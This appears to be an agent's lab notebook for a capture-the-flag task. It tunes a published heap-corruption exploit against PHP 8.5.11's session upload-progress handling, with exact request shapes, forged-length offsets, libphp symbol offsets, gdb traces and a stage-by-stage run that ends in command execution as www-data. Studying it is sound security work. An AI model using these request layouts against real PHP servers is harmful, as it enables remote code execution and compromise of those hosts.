container's `live.php` render (`cmp tmp/pn/base.html tmp/pn/ref_live.html` is clean). Both sides
serve `Server: Apache/2.4.66 (Ubuntu)` and `X-Powered-By: PHP/8.5.11`. The instance is reached over
TLS on 1337 through a local `socat` bridge (`exec_4444`, 8444 to the instance, 8443 to the
container, `SSL_CERT_FILE=tmp/pn/tls.crt` for the self-signed chain).

### The control: one php.ini line moves the PoC from one-shot to failure

`3em0/php2shell`'s own target container (`php2shell-target`, image `php:8.5.11-apache`, port 8088,
the same `docker/www/live.php`) was driven with `exploit.py --no-auto-offsets -c id`:

| container `display_errors` | result |
| --- | --- |
| `On`  | leaks stage 1 on the first attempt |
| `Off` | `HEAP_LEAK_FAILED` on 3 of 3 attempts |

That is exactly the instance's behaviour, and it matches the warning count measured there: the
classic A request returns 0 warnings on the instance and 3 on the container with `On`. `display_errors`
is set in the bind-mounted `~/github-others/php2shell/docker/php.ini` and verified inside with
`php -i` (`display_errors Off`, `max_input_vars 1000`, `memory_limit 8M`). So the instance is the
author's container with warnings hidden, and hidden warnings are what breaks the one-shot.

### The off-mode A request does reproduce on PHP 8.5.11

`docs/DISPLAY_ERRORS_OFF.md` is the authoritative recipe (read in full; the `tools/send_a_oom5.py`,
`send_b_open.py`, `trial_ab.sh`, `g_bins.gdb` and `logs/` it cites are not in the repo, which has a
single commit `e0c786b` and only `exploit.py`, `docker/`, `docs/`, `scripts/matrix.sh`). Phase A is
`F=0 S=62 NB=235 BL=15000 X=208 K=0 KL=4000 FL=103`, and the OOM has to land on the first
allocation of `php_session_send_cookie()`, `zend_string_safe_alloc(3,32,0,0)` (121 bytes, bin 128),
with `free_slot[11] == NULL` and `free_pages == 0`.

A Go driver for it now lives in `solver/dgwsoff/main.go` (`bin/dgwsoff`): it lays out A with the
session fields immediately before the file part so `MULTIPART_EVENT_FILE_START` triggers the OOM,
and implements both documented B variants. Against the container in `Off` mode A gives

    A HTTP/1.0 500 Internal Server Error bytes=271 warns=0 cookie=32

which is the author's published signature, byte for byte, on PHP 8.5.11.

### Phase B is flat on 8.5.11, and the gdb oracle says why

B stays at `cookie=32 decoded=32` for both `forge` and `shift` across `BN` 128 to 900,
`BB1_LEN` {1048543, 1048551, 1048567}, `BF_LEN` {1041368, 1041384, 1041400} and `X` {204, 206, 208,
210, 212}. The worker survives A and B (`-check` returns 200 before and after), so the `mod_data`
SRUN-page trick of section 6.1 holds with our field shape; only the reclaim misses.

The container has `gdb`, and `libphp.so` at `/usr/lib/apache2/modules/libphp.so` keeps a full
symtab (`php_url_encode`, `php_session_reset_id`, `ps_open_files`, `ps_srlzr_decode_php`,
`zend_mm_safe_error`). Attaching to the single Apache worker and running one A request gives, for
every `X` from 140 to 420, the same three lines:

    PS_OPEN_FILES
    URL_ENCODE s=0x7f91cb9fe018 len=32
    MM_SAFE_ERROR
    #0 zend_mm_safe_error  #1 zend_mm_alloc_pages  #2 _emalloc_large
    #3 php_var_unserialize_init  #4 ps_srlzr_decode_php  #5 php_session_decode
    #6 php_session_initialize

On PHP 8.5.11 the OOM fires on a **large** allocation inside the session decode, not on the
cookie's 121-byte `zend_string_safe_alloc`. The bin-128 invariant the recipe is built on is
therefore never established, and B's raw buffers have no freed id page to reclaim: the oracle
prints `URL_ENCODE len=32` for B, the unmodified id. The off-mode constants in the doc were tuned
against the author's build, and this is the measurement that says they have to be re-derived for
8.5.11 rather than swept.

### The instance's memory shape, measured

`dgwssoff` against the instance through the TLS bridge:

- one big field is accepted up to 896 MB (reset at 1024 and 1536 MB), always `200`, 3682 bytes,
  `cookie=0`, so the fill does not reach the memory limit on its own;
- page-aligned fill of `(4 MiB - 25)`-byte values: 200 and 240 blocks (800 and 960 MB) are fine,
  280 and above give `HTTP/1.1 413 Request Entity Too Large`, so the body limit is about 1 GB;
- with values copied twice, a live set near 2 GB, which puts `memory_limit` far above 8M;
- the author's off-mode A numbers return `200`, 3746 bytes, `cookie=32`, no OOM, and adding the
  warm-up fields (`-awarm 60 -aw64 32 -ax 204`) does not change that;
- `exploit.py --huge-mb 900` gives `HEAP_LEAK_FAILED`, `--huge-mb 1000` core-dumps the Python
  client, so simply resizing the PoC's OOM field does not reach stage 1 either.

The remaining work is to walk A's fill to the instance's own limit with the 4 MiB blocks (the
`max_input_vars=1000` budget counts every part, so `NB + X + 62 + 3 <= 1000`), watch for the first
`500`, and only then run B at that `(NB, X)`. The oracle in the container is the fast loop for
re-tuning the B sizes, because it reports `URL_ENCODE len=` directly instead of leaving the length
to be inferred from the cookie.

## 130 Live-instance fill map, a second PHP version, and the B header-patch grid

Instance `den-gode-gamle-web-server-8c26bda6ba880cb3` (TLS via socat `8444`, expires 2026-12-03T13:44:12Z):

* `Server: Apache/2.4.66 (Ubuntu)`, `X-Powered-By: PHP/8.5.11` - same versions as the container.
* `/` and `/index.php` both answer `200` with the same 3431-byte page; `/live.php` is `404`. The page body is byte-for-byte the container `live.php` output with `display_errors` off (`<h1>NC3 Web Server</h1>` + `PHP Version: 8.5.11` + 512 x `A`) and the classic leak gives `cookie=32 decoded=32` there too, so the instance and the container are the same target, off mode on both.
* Fill sweep at `BL = 4*1024*1024-25`: `NB=200` and `NB=240` -> `200`, body 3682 B, `cookie=0` (no OOM); `NB=256` -> `413` (so the post/body cap is about 1 GB); `NB=236, 240, 244` with `-ax 204 -axl 231`, and `NB=246..252`, return **no response at all** (`bytes=0`), which is the worker reset that the author documents as the OOM. The author off-mode A constants (`-awarm 60 -aw64 32 -ax 204`, `NB=235`) give `200 / 3746 B / cookie=32`, i.e. no OOM, on the instance.
* Phase B stays flat at `cookie=32 decoded=32` on the instance in every configuration tried (forge with `BB1/BF`, shift with `BVAL_OFF=0x78 BVAL_LEN=0x4000`, small A, single connection): nothing is reclaimed because A did not produce an OOM.

**Second PHP version.** Started `php2shell-8426` (`php:8.4.26-apache`, the pin in the upstream `docker-compose.yml`) on `127.0.0.1:8089`, same bind mounts (`docker/www`, `out`, `docker/php.ini`, `docker/apache.conf`). It behaves **identically** to 8.5.11 in off mode:

```
A HTTP/1.0 500 Internal Server Error bytes=271 warns=0 cookie=32
B HTTP/1.1 200 OK bytes=3691 warns=0 cookie=32 decoded=32
```

and the author`s own `exploit.py` also fails there 3/3 with `HEAP_LEAK_FAILED`, same as on 8.5.11. Version drift is therefore not the reason the published off-mode constants miss; the missing `tools/*.py` (single commit `e0c786b`, branch `main` only) hold the real A/B shapes.

**Tool additions in `solver/dgwsoff`.**

* `-bhdr` (default 1) writes the full 24-byte `zend_string` header in B at `off-24`: `gc = 0x4141414141414141` (so `ZEND_GC_TYPE` stays IS_STRING), `h = 0`, `len` at `off`; `-bhdr 0` patches `len` only.
* `-single` sends A and B on one keep-alive connection (`pair()`/`roundTrip()`), so both requests hit the same prefork worker on a multi-worker target. It falls back to a fresh connection when A closes.
* Gotcha worth remembering: `-b none` means **skip B entirely**, so the early "B is flat at 32" grids only exercised A. `-b shift` and `-b forge` are the B variants.
* With the header patch, B`s outcome now depends on `-bvaloff`: at `-bvallen 40` **every** offset from 24 to 216 in steps of 8 returns `bytes=0 / cookie=0 / decoded=0` (worker reset, i.e. the forged length is being consumed), and at `-bvallen 4000` most offsets do the same while a few give `200 / cookie=32`. No offset has produced a long cookie yet.
* `gdb` with a `SIGSEGV`/`SIGBUS` catchpoint attached to the container worker shows **no signal** during B, so the reset is a clean `zend_mm` free-path restart rather than a segfault in the encoded copy.

### PHP 8.5.11 source: what actually produces the off-mode cookie

The source tarball is inside the image (`/usr/src/php.tar.xz`), extracted to `tmp/phpsrc/php-8.5.11`. The printed cookie is produced in `ext/session/session.c:1393`:

```c
e_id = php_url_encode(ZSTR_VAL(PS(id)), ZSTR_LEN(PS(id)));   /* php_session_send_cookie() */
```

so the leak is entirely about which chunk `PS(id)` points at when the header is written, exactly as the doc says. Two assignments matter:

* `session.c:1585` `PS(id) = zend_string_copy(Z_STR_P(proposed_session_id));` in `php_session_initialize()` - the normal path, taken when the script calls `session_start()`, i.e. **after** the whole `$_POST` array has been built.
* `session.c:3265` `PS(id) = zend_string_copy(Z_STR(progress->sid)); PS(send_cookie) = 0;` in the `MULTIPART_EVENT_FILE_START` branch of `php_session_rfc1867_...`, i.e. during the multipart scan, when a `PHP_SESSION_UPLOAD_PROGRESS` field is present. That branch re-runs `php_rinit_session(0)` and suppresses the cookie for the progress session, so the cookie the client sees comes from the later `session_start()` copy.

Both are copies (`zend_string_copy`), so the length cannot be forged from the request side: it is `strlen(sid)` = 32. The off-mode trick has to make the *chunk* be reused by something whose `len` field we wrote, which is why the recipe needs a specific free/reuse sequence, not just a big POST.

**PoC against the live instance**: `exploit.py -u https://localhost:8444/index.php -c PHPSESSID --retries 2 --no-auto-offsets` -> `HEAP_LEAK_FAILED` after 2 attempts, the same as on both containers. The classic (display_errors On style) probe on the instance also stays at `cookie=32 decoded=32` with `hits=0`.

### Follow-ups from the same session (instance window closed 13:44Z)

* Two-tier fill on the instance (`-anb 250 -abl 4194303 -ax 600` with `-axl` 2048/3072/4096/6144/8192) returns `bytes=0` at every step - a reset with no `500`, so the large-field OOM and the 500-with-cookie path are different pages of the heap.
* Keep-alive A+B (`-single`) at `NB=244` gave `A bytes=0` then `B 200 / 3682 / cookie=0`: after A resets the worker, B runs on a fresh worker, so it leaks nothing. Same for `NB=248` (`B 200 / 3746 / cookie=32`).
* `-bfile` (a file part inside B) and `-btn/-btv` (a trailing long-name field just before `PHPSESSID`) were added to `dgwssoff` from the source reading: B stays at `cookie=32` for file parts 0/8/1024 and for trailing names 39/97/103/111/121, with B value lengths 32/39/40/96/103/104 (the bins that a 32-char generated id or a ~98-char supplied id would use).
* `gdb` catchpoint on the 8.5.11 worker, one A+B (`-b shift -bvaloff 120 -bvallen 40`): the only signal is a `SIGSEGV` whose backtrace is `accept4 <- apr_socket_accept <- ap_unixd_accept <- mod_mpm_prefork`, i.e. the corruption is noticed when the worker comes back for the next connection, not inside `php_url_encode`. So the forged header is consumed by a *free/reuse*, which is the right direction, but the reclaimed chunk is still not the one holding the cookie.

**What to try next on the container (no clock):** the doc says the reclaimed chunk must be a *session value* string, so the field order in B should mirror A exactly (`A` then the `S`-shaped 103/8 fields, then `BB1/BF`, then `PHPSESSID`/progress), and the patched element must sit at the same array index in both requests. The published off-mode shapes never do that, which is the remaining difference from the missing `tools/send_b_open.py`.

### What the off-mode cookie chunk actually holds (gdb, php_url_encode)

Breakpoint on `php_url_encode` (`$rdi` = data pointer, `$rsi` = length), one A+B with `-anb 248 -abl 4194303 -ax 204 -axl 231 -bn 160 -bvl 231 -bvaloff 120 -bvallen 16384`:

```text
=== UE s=0x7f3ac9c8f018 len=32
0x7f3ac9c8f000: 0x0000001600000001 0x0000000000000000   <- gc (refcount 1, IS_STRING), h
0x7f3ac9c8f010: 0x0000000000000020 0x6264376165306137   <- len = 32, then "7ae0a7bd"
0x7f3ac9c8f020: 0x6637373635393230 0x3166333032663930   <- "0925667f" "09f202d1"
0x7f3ac9c8f030: 0x6531323130636435 0x74f27a0ad502db00   <- "5cd0121e" then the next chunk header
0x7f3ac9c8f040: 0x00007f3ac9c8f080 0x0000000000000000   <- a heap pointer, the stage-2 deref target
```

Reading: the id is a *fresh* 32-char hex string generated by `php_session_create_id()` (`gc = 0x1600000001` = refcount 1 + IS_STRING), not a reuse of one of our POST chunks. Its allocation is `32 + 1 + 24 = 57 -> chunk 64`, so it is served from the **bin-64** free list, which is why patching 231-byte values (chunk 256) can never show up in the cookie. The neighbouring chunk starts with a pointer into the same arena (`0x7f3ac9c8f080`), which is the value stage 2 dereferences.

Consequence for the off-mode shape: what has to be tuned is the *bin-64* free list, and the doc does that with the `S` fields (103-byte name, 8-byte value) - two live slots plus one transient per field - so that by `X ~= 208` the bin-64 head points at a chunk our data still fills. Patching only the 256-bin values (what `dgwssoff` did so far) cannot move the length. Scripts: `tmp/pn/ue4.gdb` (prints `s`, `len` and 10 words before `s`), `tmp/pn/crash.gdb` (SIGSEGV/SIGBUS with `bt 12`).

### Supplied session-id length, and where the free has to come from

`-sidlen` was added: it sends `Cookie: PHPSESSID=` with that many `0` characters, which decides the chunk size PHP copies the token into (`sidlen + 25`). Swept 0 (PHP generates), 32, 64, 98, 128, 231, 255 on the container with the OOM A and a patched B: **every** setting still returns a 32-character cookie, so the supplied length alone does not move it.

From `ext/session/session.c` the only place the cookie string can be freed early is the upload-progress branch at line 3265:

```c
php_rinit_session(0);
PS(id) = zend_string_copy(Z_STR(progress->sid));
PS(send_cookie) = 0;
```

so the shape has to make that assignment happen and then have the chunk it released be taken by something whose `len` we wrote. B currently has no file part, so `MULTIPART_EVENT_FILE_START` never runs and `PS(id)` is set exactly once - the next experiment is a B that carries a small file part with a long `filename` (the branch copies `data->name` and `*data->filename` into fresh strings right next to the `PS(id)` release), with the field name lengths matched to the bin of the supplied `Cookie` token.

### Shape search on the container after the source reading (13:36-13:42Z)

All runs are A (the OOM fill) followed by B on one keep-alive connection (`-single`), target `php2shell-target` (PHP 8.5.11, `display_errors = Off`), A = `-anb 248 -abl 4194303 -ax 204 -axl 231`, B = `-bn 160` with one patched element. Every line below is the B result:

| knob | values tried | B |
| --- | --- | --- |
| `-bvl` (element length) | 32, 39, 40, 96, 103, 104, 231 | `200 / cookie=32` |
| `-bhdr` (header placement) | 0 = `len` at `-bvaloff`; 1 = `gc`,`h`,`len` at off-24/-16/0; 2 = `gc`,`h`,`len` at off/off+8/off+16 | `200 / cookie=32` |
| `-bfile` (file part inside B) | 0, 8, 1024 | `200 / cookie=32` |
| `-bfn` (B file part name length) | 8, 32, 39, 63, 96, 103, 127 | `200 / cookie=32` (only `-bfile 8 -bfn 8 -sidlen 32` reset the worker once) |
| `-sidlen` (supplied `Cookie: PHPSESSID=`) | 0, 32, 64, 98, 128, 231, 255 | `200 / cookie=32` |
| `-btn/-btv` (trailing field before `PHPSESSID`) | names 39..127, values 8/97 | `200 / cookie=32` |

The A shape itself has three distinct signatures, which is why "did A OOM?" cannot be answered from the status line alone:

| A | meaning |
| --- | --- |
| `200 / 3645 B / cookie=0` | no session cookie echoed, so the `PHP_SESSION_UPLOAD_PROGRESS` field never ran (variable count above `max_input_vars`) |
| `200 / 3746 B / cookie=32` | session started, no OOM |
| `HTTP/1.0 500 / 271 B / cookie=32` | the documented OOM, reply still arrives |
| no reply (`bytes=0`) | worker reset, usually the same OOM but the reply is lost |

Conclusion so far: with the published off-mode constants, phase B is flat at `cookie=32` on the container and on the live instance across every knob above. The gdb view (`=== UE ...`) shows why - the cookie is a fresh 32-hex-char `php_session_create_id()` string in a 64-byte chunk, so a reclaimed chunk has to come from the *bin 64* list, which the `S` (103/8) fields and the transient per field are supposed to steer. The unpublished `tools/send_a_oom5.py` / `send_b_open.py` hold that pairing.

## 131. Where the session id actually comes from, and the PoC's real stage-1 shape

Fresh instance `den-gode-gamle-web-server-8c26bda6ba880cb3` created 13:42:04Z, expires 14:42:04Z, bridged through socat `8444` (exec_4630).

### Reading the PHP 8.5.11 source (`tmp/phpsrc/php-8.5.11`)

`ext/session/session.c`:

| line | what it does |
| --- | --- |
| 1393 | `e_id = php_url_encode(ZSTR_VAL(PS(id)), ZSTR_LEN(PS(id)))` - the only thing that decides the reply cookie, so the leak is always `ZSTR_LEN(PS(id))` |
| 1556 | `try_find_session_id_in_cookies()` - `PS(id) = zend_string_copy($_COOKIE["PHPSESSID"])`, `send_cookie = 0`; only runs while `PS(id)` is still NULL |
| 1571 | `proposed_session_id_to_session_id()` - the shared copy, non-string falls back to generate + `send_cookie = 1` |
| 1571-1590 | `php_session_initialize()` - no id: `s_create_sid()` + `send_cookie = 1`; with `use_strict_mode` a missing session file also regenerates |
| 3200 | `MULTIPART_EVENT_FORMDATA` - a POST field named `PHPSESSID` sets `progress->sid = ZVAL_STRINGL(value)`; the `PHP_SESSION_UPLOAD_PROGRESS` field sets `progress->key` and calls `php_session_rfc1867_early_find_sid()`, which looks in COOKIE then GET and sets `apply_trans_sid` |
| 3233 | `MULTIPART_EVENT_FILE_START` - on the *first* file: `php_rinit_session(0); PS(id) = zend_string_copy(progress->sid); PS(send_cookie) = 0;` |

Consequences, all confirmed by gdb (`tmp/pn/ue4.gdb`, `tmp/pn/ue5.gdb`):

- `php_session_create_id()` fires on every B even when a `Cookie: PHPSESSID=<98 chars>` is supplied, so the reply is the generated id, not our token. `session.c:1556` never finds `$_COOKIE` because the challenge page (`work/index.php`, 105 lines) is pure static HTML and never touches a PHP superglobal.
- Field order in B decides which branch runs. With the file part **before** `PHPSESSID`/`PHP_SESSION_UPLOAD_PROGRESS` (the old default) `FILE_START` runs while `progress->sid` is still undefined, so the session is created normally: `cookie=32`. With the file part **after** both fields (`-border`) the branch runs and clears `send_cookie`: `cookie=0`.
- The generated id's header is written by `zend_string_alloc(32)`, so a long cookie needs the *forged* 8 bytes to land on that chunk's `len`, i.e. it is a positional problem, not a bin-selection problem.

### Container configuration truth

`/usr/local/etc/php/conf.d/zz-php2shell.ini` (mounted read-only, so `sed -i` fails; rewrite with `sed ... > /tmp/zz.ini && cat /tmp/zz.ini > file`, and note `/var/www/html` is also read-only so `.htaccess` needs a container restart):

```
display_errors = Off        (restored to On at the end of the session)
memory_limit = 8M
session.save_path = "/tmp"
session.use_strict_mode = 0
session.use_cookies = 1
session.upload_progress.enabled = On, cleanup = On
session.auto_start = Off
session.sid_length = 32
```

### New tool `bin/dgwspoc` - a faithful Go port of `exploit.py` stage 1

`challenges/Den_gode_gamle_web_server/solver/dgwspoc/main.go`. It sends exactly the pair the PoC sends, which differs from our reconstruction:

- **A**: 1001 fields `p%04d` = `"x"`, then `PHPSESSID` = `"\x00"`, then `PHP_SESSION_UPLOAD_PROGRESS` = `"pwn"`, then a file part `f` / `a.txt` / 64 × `A`, then one field `big` = `huge_mb` (default 12) MiB of `B`.
- **B**: `PHPSESSID` = `SID` = `attacksessionid0001` (19 chars), `PHP_SESSION_UPLOAD_PROGRESS` = `"pwn"`, then `stage1_n` (841 on the `official` profile, 892 on `lab`) filler fields named `1000..`, values `(f"v%04d" + "x"*44)[:48]`, and finally field `1999` = a 79-byte value with `<Q 0x1000` at offset `0x10` and `'L'` at `0x18`.

The per-profile `stage1_n` is the tuning knob that slides that 79-byte value onto the id chunk's `len`; it is the unpublished part of `tools/send_b_open.py`.

Results: container (off mode) `200 / 3649 B / cookie=0`; instance `200 / 3750 B / cookie=32 decoded=32`, cookie `7d76828b61e0e91459ed2c254c7a99a9` (the generated id).

### dgwsoff additions this stretch

`-sidch` (fill character of the supplied cookie token), `-pslen` / `-psch` (length and fill of the POST `PHPSESSID` field, i.e. `progress->sid`), `-border` (emit the file part after the session fields in B).

### Grids run this stretch, all `cookie=32 decoded=32`

| shape | values |
| --- | --- |
| chunk-matched `-sidlen L -bvl L -bhdr 2 -bvaloff 0 -bvallen 16384`, instance, `-single` | L = 39, 98, 103, 231 |
| same on the container | L = 39, 98, 103, 231 × `-bhdr` 1, 2 |
| `-aulen` (progress value length) | 3, 8, 32, 40, 98, 127, 231, 400 |
| `-pslen` (POST `PHPSESSID` length) × `-border` | 1, 8, 32, 40, 98, 103, 127, 231 × 0, 1 (`pslen=98 border=1` reset the worker once) |

## 132. `display_errors = On` is what makes the PoC's stage-1 pair leak, and the off-mode
### world only has two states

The container is the fast oracle (same PHP 8.5.11, same ini family as the instance, one
request round trip in milliseconds instead of ~15 s over the TLS bridge to the instance), so
the PoC's stage-1 pair was run against it while the instance sweep ran in parallel.

**The decisive ini knob is `display_errors`, not `session.auto_start`.** Matrix, PoC shape
(`bin/dgwspoc`, official profile: 1001 `p%04d` fields, `PHPSESSID="\x00"`, progress `"pwn"`,
file part `f`/`a.txt`/64×A, one `big` field, 841 numeric fillers, forged field `1999`):

| ini | result |
| --- | --- |
| `display_errors = On`, `session.auto_start = 1` | `cookie=11468 decoded=7782` — **the leak** |
| `display_errors = Off`, `session.auto_start = 1` | `cookie=32` |
| `display_errors = Off`, `session.auto_start = 0` | `cookie=32` at `-huge-mb 1`, `cookie=0` at `-huge-mb >= 2` |
| `display_errors = On`, `session.auto_start = 0` | `cookie=11468 decoded=7782` — **the leak** |
| `display_errors = Off`, `auto_start = 0`, `output_buffering = 4096` | `cookie=0` |

The 7782-byte leak is saved in `tmp/pn/leakon.resp` (15859-byte raw response). Its decoded
body is the expected stage-1 payload: runs of heap bytes with repeating `0x7F…` pointers
every 64 bytes, plus `'L'`/`'A'` filler residue from our own request, which is what the
allocator reuses for `PS(id)`. `chunk_base_from_cookie`-style grouping was not yet run
against it; that is the next thing to do on the container, which now leaks on demand.

The On response also carries four PHP warnings, which pin down what the request does:

```
PHP Request Startup: Failed to read session data: files (path: /tmp)
PHP Request Startup: Failed to write session data (files). ... session.save_path ... (/tmp)
PHP Request Startup: Session cookie cannot be sent after headers have already been sent
PHP Request Startup: Session ID is too long or contains illegal characters. Only the
  A-Z, a-z, 0-9, '-', and ',' characters are allowed
```

The last one comes from A's `PHPSESSID = "\x00"` field, and the pair of read/write warnings
is the `files` handler path that allocates the long string the id later reuses. The working
theory: with `display_errors On` the request output layer keeps long strings alive until
end of request, so the chunk the id lands on at the *next* request carries a long `len`
field; with errors Off the id reuses either the previous 32-char id or the empty POST
`PHPSESSID` copy, which is exactly the two states we see.

Two sweeps were launched against the live instance (`...-8c26bda6ba880cb3`, bridged to
`127.0.0.1:8444`) with the same shape: `stage1_n` 820..860 step 1 at `-huge-mb 12`, and
820..1500 step 6 at `-huge-mb 1` (the smaller huge field cuts a round trip to a few
seconds). Both only print values where the decoded cookie length is not 32. At the time of
writing, 820..860 has produced `decoded=32` for every value tried so far.

The instance page emits no notices, so its `display_errors` is Off, and neither
`display_errors` nor `output_buffering` can be set per request under
`PHP_SESSION_UPLOAD_PROGRESS`. So the stage-1 question is which request shape puts a long
zend_string under the id chunk while errors are Off.

`bin/dgwspoc` gained `-hex` (print the cookie bytes as hex, which distinguishes a generated
hex id such as `c4fbd097d802d12ed97f9e831457dc1b` from reused heap bytes) and `-bcount N`
(one A followed by N Bs, to walk the heap state forward without re-warming). `-bcount 12`
at `-huge-mb` 1 and 12 stayed inside {0, 32}, as did a 42-point grid of `-huge-mb` {1,3,5,
7,9,12} × `-stage1-n` {835,837,…,847}. Repeating the whole run with a fixed `-sid` also
stayed flat, so the session file read buffer is not the source of the long string.

Container ini state after this stretch: `display_errors = Off`, `session.auto_start = 0`,
`output_buffering = 4096` (the last only to test the buffering theory). `docker/php.ini.bak-off`
still holds the plain Off/Off variant.

## 133. The PoC runs end to end on the container, so stage 1 on the instance is the only gap

`python3 exploit.py -u http://127.0.0.1:8088/live.php --offsets-file out/offsets.env
--retries 4 --no-pre-rotate --no-retry-rotate` with `P2S_DUMP` set gave full code execution
in the lab container on the first stage-1 attempt:

```
[*] stage 1: heap leak (attempt 1/4)
[+] chunk base = 0x7f7af4200000
[*] stage 2: libphp leak (attempt 1/4)
[+] libphp base = 0x7f7af0c00000
[*] stage 3: HTDATA=0x7f7af42690d8 ZIF=0x7f7af11996e0
[+] W3 attempt 1
PROOF: uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

The offsets came from the container's own `libphp.so` (`zif_system 0x5996e0`,
`zval_ptr_dtor 0x7b47a0`), written to `out/offsets.env`, with `htdata = 0x690d8`. Those are
the same numbers the instance's `work/libphp.so` (PHP 8.5.11) should use, so stage 2 and 3
need no further work once stage 1 lands.

Two things matter for reproducing that state:

1. The PoC's own worker rotation is not required — `--no-pre-rotate --no-retry-rotate` works.
2. The leaking state needs `display_errors = On`. `session.auto_start` and
   `session.use_only_cookies` do not matter on their own: with errors On the pair
   (auto_start 0/1) × (use_only_cookies 0/1) gave `0, 0, 32, 32`.

The 7782-byte leak was then captured twice, and the same shape later fell back to `32` and
`0` after the sibling chat's lab work swapped `docker/www/live.php` between the 3431-byte
trimmed page and a ~15.4 KB page. Response size tracks the page: `3649`/`3823` bytes for the
3431-byte page, `15850` for the padded one. A padded 12 KB comment reproduces the response
size but not the leak, so page *content* also matters; the original 15.4 KB page is not
saved in `tmp/pn/` (`base.html` is the 3431-byte version).

With errors Off (the instance's config) an ini scan produced only the same two length
classes. Baseline `0`; `memory_limit = 32M` moved it to `32`; `session.upload_progress.cleanup
= Off`, `session.use_strict_mode = 1`, `output_buffering = 4096`, `session.serialize_handler
= json`, `max_input_vars = 5000`, `session.use_only_cookies = 0` and the cleanup+strict pair
all stayed `0`. A 42-point grid of `-huge-mb` × `-stage1-n` and an 18-point grid of
`-ncookies` × `-cookielen` stayed inside {0, 32}.

Request-side knobs that did nothing for the length: `-forge-len` {0x40, 0x100, 0x400, 0x1000,
0x4000} × `-forge-off` {0, 16} — the reply length does not track the forged length word, so
the forged field only matters from stage 2 onwards. Trans-sid rewriting is absent from the
body on both target and container (`use_only_cookies = 1`), so the cookie is the only channel.

Instance status: `./bin/ctf instance 26 terminate` then `create` returned the same flight
host with a fresh `expires_at` of `2026-12-03T15:01:38Z`, so the bridge on `127.0.0.1:8444`
kept working and the worker is cold. Request A on the instance contains no PHP warnings
(3686 bytes = headers + the 3431-byte page), which confirms `display_errors Off`. Observed
length classes on the instance: `32` (PoC shape, `-huge-mb 12`, `stage1_n` 820..860), `0`
(`-huge-mb 1`, `stage1_n` >= 964) and `98` for the classic single-request shape.

`bin/dgwspoc` gained `-hex`, `-bcount`, `-dumpA` (write A's response, which is how the
warning check was done) and `-ncookies`/`-cookielen`.

## 134. The Go driver's B boundary was wrong, and the instance needs its own offsets

`post()` took three arguments and used the third as the multipart boundary in the
`Content-Type` header, while `buildB()` emitted its own `BBBBBBBBBB` delimiters in the
body. The call site passed `extraCookies(bc)` there, so for over a hundred runs B was
sent with `boundary=o0=BBBBBBBBBB`: the parser accepted it, but every one of B's parts
carried 11 extra bytes, which is exactly the kind of shift that decides whether the
forged header lands on the session id.

Three more small divergences from the PoC sat behind it, all now matched:

- field parts now send no `Content-Type` line (only the file part sends
  `application/octet-stream`), where the driver had added `text/plain` to every part;
- `Connection: close` instead of `keep-alive`;
- `Host: host:port` instead of `Host: x`.

`-ncookies` now defaults to 0, so the default run really is the PoC's request pair.

How it was found, which is worth repeating: `tmp/pn/cap.py` monkeypatches
`exploit.Target.post` to record the two bodies the PoC would send, and
`bin/dgwspoc -emit <prefix>` writes the driver's A and B. `cmp` said the bodies were
identical, so `tmp/pn/echo.py` (a one-shot TCP sink) captured the request headers from
each client and the diff showed the boundary at a glance.

With the fix, the driver reproduces the PoC's leak on the container at the first
attempt: `cookie=11520 decoded=7808` on `/live.php`, i.e. the same ~7.7 KB of heap the
Python exploit reads.

The leak window on the container is wide in one axis and narrow in the other. `-huge-mb`
{4,8,12,16,20,24} all leak, so the OOM field size barely matters. `-stage1-n` does:
841, 850, 860 and 870 leak, while 820 and 830 return the plain 32-char id.

The instance carries a different `libphp.so` build than the container, so the stage-2/3
offsets are not the ones the container run used. From `work/libphp.so`:
`zif_system = 0x59d8e0` and `zval_ptr_dtor = 0x7b2dd0` (the container has `0x5996e0`
and `0x7b47a0`). Saved as `tmp/pn/offsets-instance.env`; pass them with
`--zif-offset`/`--dtor-offset` and `--no-auto-offsets` rather than `--offsets-file`.

With the corrected driver the instance still returned only the 32-char class over
`-huge-mb` {2,4,8,12,16,24} x `-stage1-n` {835,838,841,844,847}.

## 135. The corrected driver leaks on the container first try, and its leak window is wide

`bin/dgwspoc` with the real boundary prints `attempt 1 b1: HTTP/1.1 200 OK
bytes=15911 cookie=11520 decoded=7808` plus `LEAK` against the container, so
the tool is now equivalent to the PoC byte for byte. `display_errors` turned
back `On` in `docker/php.ini` (from `docker/php.ini.bak-off`) makes no
difference to the driver: four consecutive runs still leak at `-huge-mb 12
-stage1-n 841`, so section 132's off-mode result was an artifact of the wrong
boundary rather than of ini state.

Measured leak windows on the container through `http://127.0.0.1:8088/live.php`
(`bytes` is the reply page, `decoded` the cookie length):

| knob | leaks | does not leak |
| --- | --- | --- |
| `-huge-mb` | 4, 8, 12, 16, 20, 24 | - |
| `-stage1-n` | 841, 850, 860, 870 | 820, 830 |
| `-forge-off` | 0x10 only | 0x00, 0x04, 0x08, 0x18, 0x20 (all `bytes=380 cookie=0`) |
| `-forge-size` | 39, 47, 63, 79, 95 | 31, 111 |
| page | `/live.php` 3431 B, `/index.php` 22 B | - |

Two conclusions. The forged `len` really must sit at `+0x10`, which confirms
the PoC's layout assumption for this PHP build, and the reply page's content is
irrelevant, so a 22-byte page is a fine target. The `-stage1-n` boundary sits
between 830 and 841: the first fillers that do not leak produce the short
`bytes=380` page, i.e. the session never starts, while every count from 841 up
leaks. That means the instance's flat 32 is a reuse miss rather than a broken
request, because a broken request shape here would give 380 rather than 32.

Sweeps launched on the instance with the corrected tool, all still
`bytes=3713 cookie=32 decoded=32`: `-huge-mb` in 2..96 crossed with
`-stage1-n` in 835, 838, 841, 844, 847; `-stage1-n` 780..950 step 3; and, in
flight, `-stage1-n` 1000..1500 step 10 (which also shows the instance accepts
far more than 1000 input variables), `-gcount` 1..12 with 48-byte GET values,
`-ncookies` 1..8 with 10/40/48-byte cookie values, `-huge-mb` 40..192, and a
dense 820..960 run with `-bcount 3` so each A state is sampled by three B's.

## 136. Sensitivity map: which request knobs actually gate the leak

Measured on the container with the corrected driver, one knob at a time at
`-huge-mb 12 -stage1-n 841` unless stated. `flat` means the plain 32-character
id; `no session` means `cookie=0`.

| knob | leaks | flat |
| --- | --- | --- |
| `-stage1-n` | 841, 851, ..., 991 (contiguous) | 820, 830; 1001 and above give no session (`bytes=4128`, then 4322) |
| `-huge-mb` at `memory_limit = 8M` | 4, 8, 12, 16, 20, 24 | - |
| `-huge-mb` at `memory_limit = 256M` | 12 | 64, 130, 200, 260 |
